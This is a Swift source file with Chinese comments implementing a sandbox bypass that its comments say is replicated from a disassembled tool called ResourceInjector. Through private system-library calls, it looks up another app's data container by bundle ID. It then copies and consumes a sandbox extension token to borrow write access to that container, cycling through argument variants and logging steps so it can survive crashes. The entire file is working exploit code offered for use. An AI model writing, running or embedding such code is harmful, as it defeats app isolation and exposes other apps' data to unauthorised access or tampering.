#if !NOINJECT
import Foundation
import Darwin

/// 越沙箱取容器 token（照 ResourceInjector 反汇编的序列复刻）。
///
/// 高系统上这些私有函数一旦参数不对，系统不是返回错误而是直接 SIGKILL。
/// 所以这里做两件事：
///   1. 每一步都先写日志到 tmp 目录，崩了下次启动能看到崩在哪一步；
///   2. 每次启动只试一种参数组合，崩过的组合自动跳过（原工具 mcmCrashCount 同思路）。
enum MCM {

    struct Variant {
        let id: Int
        let cls: UInt32
        /// 标识符是 xpc 数组还是单个字符串
        let idsAsArray: Bool
        let flags: UInt64?
    }

    /// 完全不碰 setPart（那两步在高系统上都是被系统终止），改在 identifiers / flags 上做排列
    static let variants: [Variant] = [
        Variant(id: 0, cls: 7, idsAsArray: true,  flags: 1 << 35),
        Variant(id: 1, cls: 7, idsAsArray: false, flags: 1 << 35),
        Variant(id: 2, cls: 7, idsAsArray: true,  flags: nil),
        Variant(id: 3, cls: 2, idsAsArray: true,  flags: 1 << 35),
        Variant(id: 4, cls: 2, idsAsArray: false, flags: 1 << 35)
    ]

    // MARK: - 日志 / 状态

    private static var logURL: URL {
        URL(fileURLWithPath: NSTemporaryDirectory()).appendingPathComponent("scw_mcm.log")
    }
    private static var stateURL: URL {
        URL(fileURLWithPath: NSTemporaryDirectory()).appendingPathComponent("scw_mcm_state.txt")
    }

    static func log(_ s: String) {
        let line = s + "\n"
        if let d = line.data(using: .utf8) {
            if let h = try? FileHandle(forWritingTo: logURL) {
                h.seekToEndOfFile(); h.write(d); try? h.close()
            } else {
                try? d.write(to: logURL)
            }
        }
    }

    static func readLog() -> String {
        (try? String(contentsOf: logURL, encoding: .utf8)) ?? ""
    }

    static func clearLog() {
        try? "".write(to: logURL, atomically: true, encoding: .utf8)
    }

    /// 日志最后一行以 START 开头、没有对应 END → 上次就崩在那一步
    static func pendingStep() -> String? {
        let lines = readLog().split(separator: "\n").map(String.init)
        guard let last = lines.last else { return nil }
        if last.hasPrefix("START ") && !lines.contains(where: { $0 == "END " + last.dropFirst(6) }) {
            return String(last.dropFirst(6))
        }
        return nil
    }

    private static func nextVariant() -> Int {
        let s = (try? String(contentsOf: stateURL, encoding: .utf8))?.trimmingCharacters(in: .whitespacesAndNewlines)
        let v = Int(s ?? "") ?? 0
        return min(max(v, 0), variants.count - 1)
    }

    private static func setNextVariant(_ v: Int) {
        try? String(v).write(to: stateURL, atomically: true, encoding: .utf8)
    }

    static func resetVariants() { setNextVariant(0) }

    // MARK: - 主入口

    /// 给目标容器借写权限；返回 true 表示 token 已消费成功
    @discardableResult
    static func unlock(_ bundleID: String) -> Bool {
        if let p = pendingStep() {
            // 上次崩在某步：跳过当前组合，直接换下一个
            let cur = nextVariant()
            log("NOTE 上次启动崩在 \(p)，跳过组合 \(cur)")
            if cur + 1 < variants.count { setNextVariant(cur + 1) }
        }
        let idx = nextVariant()
        clearLog()
        let v = variants[idx]
        let idsText = v.idsAsArray ? "array" : "string"
        let flagText: String = v.flags == nil ? "-" : "\(v.flags!)"
        log("RUN variant=\(v.id) class=\(v.cls) ids=\(idsText) flags=\(flagText)")
        let ok = run(v, bundleID: bundleID)
        if ok {
            setNextVariant(0)      // 成功就复位，下次还用这套
        } else if idx + 1 < variants.count {
            setNextVariant(idx + 1)
        }
        return ok
    }

    // MARK: - 具体调用

    private static func run(_ v: Variant, bundleID: String) -> Bool {
        let cm = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW)
        let xpc = dlopen("/usr/lib/system/libxpc.dylib", RTLD_NOW)
        let sb = dlopen("/usr/lib/system/libsystem_sandbox.dylib", RTLD_NOW)
        guard cm != nil else { log("END no-mcm"); return false }

        func f<T>(_ h: UnsafeMutableRawPointer?, _ n: String, _ t: T.Type) -> T? {
            guard let p = dlsym(h, n) else { return nil }
            return unsafeBitCast(p, to: T.self)
        }

        typealias Create = @convention(c) () -> UnsafeMutableRawPointer?
        typealias SetU32 = @convention(c) (UnsafeMutableRawPointer?, UInt32) -> Void
        typealias SetU64 = @convention(c) (UnsafeMutableRawPointer?, UInt64) -> Void
        typealias SetU64x2 = @convention(c) (UnsafeMutableRawPointer?, UInt64, UInt64) -> Void
        typealias SetObj = @convention(c) (UnsafeMutableRawPointer?, UnsafeMutableRawPointer?) -> Void
        typealias GetOne = @convention(c) (UnsafeMutableRawPointer?, UnsafeMutablePointer<UnsafeMutableRawPointer?>?) -> UnsafeMutableRawPointer?
        typealias GetPath = @convention(c) (UnsafeMutableRawPointer?) -> UnsafePointer<CChar>?
        typealias GetTok = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutablePointer<CChar>?
        typealias Activate = @convention(c) (UnsafeMutableRawPointer?) -> Int64
        typealias Free1 = @convention(c) (UnsafeMutableRawPointer?) -> Void
        typealias XStr = @convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?
        typealias XArr = @convention(c) (UnsafeMutablePointer<UnsafeMutableRawPointer?>?, Int) -> UnsafeMutableRawPointer?

        guard let create = f(cm, "container_query_create", Create.self),
              let setClass = f(cm, "container_query_set_class", SetU32.self),
              let setIDs = f(cm, "container_query_set_identifiers", SetObj.self),
              let getOne = f(cm, "container_query_get_single_result", GetOne.self) else {
            log("END sym-missing")
            return false
        }
        // 这个函数在高系统上是 (query, part, domain) 三个参数，实测两种传法都会被系统终止，彻底不用
        let setPart = f(cm, "container_query_operation_set_partition_domain", SetU64x2.self)
            ?? f(cm, "container_query_operation_set_part_domain", SetU64x2.self)
        let setPart1 = f(cm, "container_query_set_partition", SetU64.self)
            ?? f(cm, "container_query_set_partition_domain", SetU64.self)
        let setFlags = f(cm, "container_query_operation_set_flags", SetU64.self)
        let getPath = f(cm, "container_object_get_path", GetPath.self)
        let getTok = f(cm, "container_copy_sandbox_token", GetTok.self)
        let activate = f(cm, "container_object_sandbox_extension_activate", Activate.self)
        let qFree = f(cm, "container_query_free", Free1.self)
        let consume = f(sb, "sandbox_extension_consume", (@convention(c) (UnsafePointer<CChar>?) -> Int64).self)
        guard let xs = f(xpc, "xpc_string_create", XStr.self),
              let xa = f(xpc, "xpc_array_create", XArr.self),
              let consumeFn = consume else {
            log("END xpc-missing")
            return false
        }

        // ---- 1. 建查询 ----
        log("START create")
        guard let q = create() else { log("END create-nil"); return false }
        log("END create")
        defer { qFree?(q) }

        // ---- 2. 类 ----
        log("START setClass")
        setClass(q, v.cls)
        log("END setClass")

        // ---- 3. 标识符 ----
        log("START setIDs")
        var sObj: UnsafeMutableRawPointer? = bundleID.withCString { xs($0) }
        guard sObj != nil else { log("END xpcstr-nil"); return false }
        if v.idsAsArray {
            var arr: UnsafeMutableRawPointer? = nil
            withUnsafeMutablePointer(to: &sObj) { p in arr = xa(p, 1) }
            guard let arrObj = arr else { log("END xpcarr-nil"); return false }
            setIDs(q, arrObj)
        } else {
            setIDs(q, sObj)
        }
        log("END setIDs")

        // ---- 4. flags ----
        if let flags = v.flags, let sf = setFlags {
            log("START setFlags")
            sf(q, flags)
            log("END setFlags")
        }

        // ---- 5. 取结果 ----
        log("START getResult")
        var err: UnsafeMutableRawPointer? = nil
        let res = getOne(q, &err)
        log("END getResult obj=\(res == nil ? "nil" : "ok")")
        guard let obj = res else { return false }

        // ---- 6. 路径 ----
        if let gp = getPath {
            log("START getPath")
            if let p = gp(obj) { log("END getPath path=" + String(cString: p)) }
            else { log("END getPath nil") }
        }

        // ---- 7. token ----
        log("START getToken")
        var ok = false
        if let gt = getTok, let tk = gt(obj) {
            let h = consumeFn(UnsafePointer<CChar>(tk))
            ok = h >= 0
            log("END getToken handle=\(h)")
            free(tk)
        } else {
            log("END getToken nil")
        }
        if !ok, let act = activate {
            log("START activate")
            let h = act(obj)
            ok = h >= 0
            log("END activate handle=\(h)")
        }
        return ok
    }
}
#endif
